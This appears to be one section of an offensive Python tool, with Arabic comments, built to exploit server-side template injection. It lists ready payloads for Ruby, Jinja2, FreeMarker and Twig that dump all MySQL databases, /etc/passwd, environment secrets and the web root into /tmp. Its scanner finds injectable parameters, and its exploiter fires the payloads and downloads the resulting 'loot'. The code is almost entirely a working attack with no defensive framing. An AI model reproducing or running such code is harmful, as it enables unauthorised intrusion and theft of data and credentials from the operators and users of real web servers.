# ═══════════════════════════════════════════════════════════════
#  HASNAA ZERO – القسم 2: الحمولات وماسحات SSTI والاستغلال
# ═══════════════════════════════════════════════════════════════
class PayloadEngine:
    RUBY_RCE = [
        ('<%= %x(mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK) %>', r'(DB_OK|uid=|root:)'),
        ('<%= %x(cat /etc/passwd > /tmp/passwd.txt && echo PASS_OK) %>', r'(PASS_OK|root:)'),
        ('<%= %x(env > /tmp/env.txt && echo ENV_OK) %>', r'(ENV_OK|DB_NAME|SECRET)'),
        ('<%= %x(tar -czf /tmp/web.tar.gz /var/www 2>/dev/null && echo WEB_OK) %>', r'(WEB_OK|server)'),
        ('<%= system("id") %>', r'uid=\d+'),
    ]
    PYTHON_RCE = [
        ("{{ config.__class__.__init__.__globals__['os'].popen('mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK').read() }}", r'(DB_OK|uid=|root:)'),
        ("{{ lipsum.__globals__['os'].popen('cat /etc/passwd > /tmp/passwd.txt && echo PASS_OK').read() }}", r'(PASS_OK|root:)'),
        ("{{ get_flashed_messages.__globals__.__builtins__.open('/tmp/env.txt','w').write(__import__('os').popen('env').read()) or 'ENV_OK' }}", r'(ENV_OK|DB_NAME|SECRET)'),
        ("{{ cycler.__init__.__globals__.os.popen('id').read() }}", r'uid=\d+'),
    ]
    JAVA_RCE = [
        ('${"freemarker.template.utility.Execute"?new()("mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK")}', r'(DB_OK|uid=|root:)'),
    ]
    PHP_RCE = [
        ('{{ _self.env.getFilter("system")("mysqldump -u root --all-databases > /tmp/all_db.sql && echo DB_OK") }}', r'(DB_OK|uid=|root:)'),
    ]

class SSTIScanner:
    def __init__(self, url): self.url = url
    def scan(self):
        for p in ["{{7*7}}", "${7*7}", "<%= 7*7 %>"]:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
            if r and re.search(r'\b49\b', r.text): return [p]
        return []

class SSTIRCEExploiter:
    def __init__(self, url): self.url = url
    def exploit(self, found):
        if not found: return None
        engine = "python" if "{{" in found[0] else "ruby"
        log_print(f"   Engine: {engine}")
        payloads = getattr(PayloadEngine, f"{engine.upper()}_RCE", PayloadEngine.PYTHON_RCE)
        results = []
        for cmd, pattern in payloads:
            r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(cmd)}")
            if r and re.search(pattern, r.text): results.append(cmd)
        if results:
            self._download_loot()
            return f"RCE_SUCCESS: {len(results)} commands"
        return "Variable dump" if engine == "ruby" else None

    def _download_loot(self):
        os.makedirs(DOWNLOAD_DIR, exist_ok=True)
        for f in ["/tmp/all_db.sql", "/tmp/passwd.txt", "/tmp/env.txt", "/tmp/web.tar.gz"]:
            try:
                p = f'<%= File.read("{f}") %>'
                r = safe_request("GET", f"{self.url}/?q={urllib.parse.quote(p)}")
                if r and len(r.text) > 10:
                    with open(os.path.join(DOWNLOAD_DIR, os.path.basename(f)), "w") as fh: fh.write(r.text)
                    log_print(f"   📥 Downloaded: {os.path.basename(f)}")
            except: pass

print("✅ تم تثبيت القسم 2 من 5")
